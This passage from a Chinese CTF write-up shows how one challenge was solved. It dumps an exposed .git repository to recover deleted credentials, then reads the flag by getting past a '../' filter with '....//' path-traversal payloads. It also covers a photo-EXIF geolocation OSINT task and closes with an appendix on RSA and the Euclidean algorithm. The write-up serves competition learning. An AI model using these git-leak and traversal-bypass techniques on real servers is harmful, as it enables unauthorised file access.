考察知识点：ssti漏洞jinja2模板,python沙箱逃逸

---

#### >>流光焰火_Revenge

> 交接记录似乎已经被清理；但夏夜展演留下的痕迹，真的会完全消失吗？

进入容器，按照[流光焰火](####>>流光焰火)的套路，先下载一下git仓库。

```text
py GitHack.py http://ctf.zypc.xupt.edu.cn:50928/.git/
```

![image-20260912215358427](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260912215358427.png)

这次没有提供账户的信息，尝试寻找仓库的修改记录，使用工具`git-dumper`：

```bash
git-dumper http://ctf.zypc.xupt.edu.cn:50928/.git/ C:/Users/Administrator/Desktop
```

得到一个`.git`文件夹,在文件夹打开`git bash`,输入:

```bash
git log
```

查看到了修改日志,如下:

![image-20260912223603574](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260912223603574.png)

发现bba0e开头请求将`handoff`文件del了,因此尝试查看这一次改动:

```bash
git show bba0e
```

![image-20260912223806865](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260912223806865.png)

成功得到了账密，登录`http://ctf.zypc.xupt.edu.cn:50928/login.php`,同样是一个可以读取文件的控制台.尝试通过**目录穿越**读取flag.

但是经过多个返回后都找不到`etc/passwd`,说明很有可能系统将`../`给屏蔽了!

于是开始尝试一些绕过方法,如:

```text
%2e%2e%2fetc/passwd
..%2f..%2fetc/passwd
...
```

最后使用`....//`成功绕过,如下:

![image-20260912224316445](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260912224316445.png)

**原理就是:系统从输入的第一个字符开始读取,每读取到`../`就直接删除.但这样做的弊端就是会错过开头的`..`和结尾的`/`,实现了完整的`../`的渗入**

于是读取flag,输入:

```text
....//....//....//....//....//flag
```

得到flag:

```text
zypc{504c0fb6-ac41-4bf9-8d2c-ca4535717513}
```

考察知识点:git泄露,目录穿越

---

## osint部分

### **——week2——**

#### >>康可的断片回忆录

> 附件：IMG_4757.HEIC

图片是一家餐厅。先查看图片的**属性**，得到拍摄的经纬度：

![image-20260903121336177](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260903121336177.png)

然后在手机上找一个支持gps定位的app，查找经纬：

![Screenshot_2026-09-03-12-07-13-36_d31bb2f0f88ec2.](C:\Users\Administrator\Downloads\Screenshot_2026-09-03-12-07-13-36_d31bb2f0f88ec2..jpg)


所以flag就是————

```text
zypc{学府大街}
```

考察知识点：信息检索

---

## 附录：填一些坑:)

### RSA算法

你迷路了？点这里返回[>>RSA 入门](#>>RSA 入门)

**非对称加密算法**

原理：

1.两个大素数p和q,假设两数长度一样

2.计算n=pq

3.计算欧拉函数:
$$
\varphi(n)=(p-1)(q-1)
$$
4.选取加密密钥e,其与phi(n)互质,合适的e可以加快加解密速度.e的常用值有3,17,65537(2^16+1)

5.使用**扩展欧几里得算法**(辗转相除法)求出e模phi(n)的逆元d,即:
$$
ed \equiv 1 mod \varphi(n)
$$
6.m明文，c密文，加密公式为：
$$
c=m^emodn
$$
相应的，解密公式反过来即可。

但是由于数字太大，一般使用**快速幂取模**，分布计算减小计算量

而python自带的pow()可以自动实现快速幂取模，所以上式的加密公式也可以写成：

> pow(m,e,n)

### 扩展欧几里得算法:

首先是mod符号,意思是"按模......",比如:
$$
a\equiv b (mod m)
$$
读作**a与b模m同余**,定义为**m整除(a-b)**

对于上述的
$$
ed \equiv 1 mod \varphi(n)
$$
意为:

> (ed-1)能被phi(n)整除，或是**ed 和 1 除以 φ(n) 的余数相同**
>
> 其中d就是**模逆元**

即存在k,使得:
$$
(ed-1)/\varphi(n)=k
$$

$$
k·\varphi(n)=ed-1
$$

顺便附上一个c语言编写的计算最大公约数的程序：

```c
#include<stdio.h>
int main(void)
{
	int a, b, c;
	int temp1,temp2,min,max;
	scanf("%d %d %d", &a, &b, &c);// 即min/max
	temp1 = a > b ? a : b;
	temp2 = a < b ? a : b;
	max = temp1 > c ? temp1 : c;
	min = temp2 < c ? temp2 : c;
	int t;//此处利用 辗转相除法（欧几里得算法） 得到max和min的最大公约数
	int m = max;
	int n = min;
	while (n != 0)
	{
		t = m % n;
		m = n;
		n = t;
	}
	printf("%d/%d", min/m, max/m);
	return 0;
}
```

同时附上一个欧几里得算法的实例(<u>来源于百度百科</u>)：

>假如需要求 1997 和 615 两个正整数的最大公约数，用欧几里得算法，是这样进行的：
>
>1997 ÷ 615 = 3 (余 152)
>
>615 ÷ 152 = 4(余7)
>
>152 ÷ 7 = 21(余5)
>
>7 ÷ 5 = 1 (余2)
>
>5 ÷ 2 = 2 (余1)
>
>2 ÷ 1 = 2 (余0)
>
>以除数和余数反复做除法运算，当余数为 0 时（即除数可以**整除**被除数），可得当前中的被除数、除数的最大公约数是除数，根据欧几里得算法原理，就得出了 1997 和 615 的最大公约数 1。

先用大数a除以小数b（算式1），得到的余数作为算式2的除数，而算式1的除数作为算式2的被除数；循环直到余数为0，得到的除数就是最大公约数，也就是gcb（a,b）

## 结语

声明：除部分代码和引用来自网络或ai，其余题解均由suiya111手打。

用到的颜色：

<font color="green">green</font>

<font color="#F381A5">#F381A5</font>

<font color="#286EAF">#286EAF</font>

<font color="#DE8E1E">#DE8E1E</font>

<font color="#6345BE">#6345BE</font>

<font color="#22B14C">#22B14C</font>

<font color="#00A2E8">#00A2E8</font>

<font color="#1E8C6A">#1E8C6A</font>

<font color="red">red</font>

感谢观看~~~
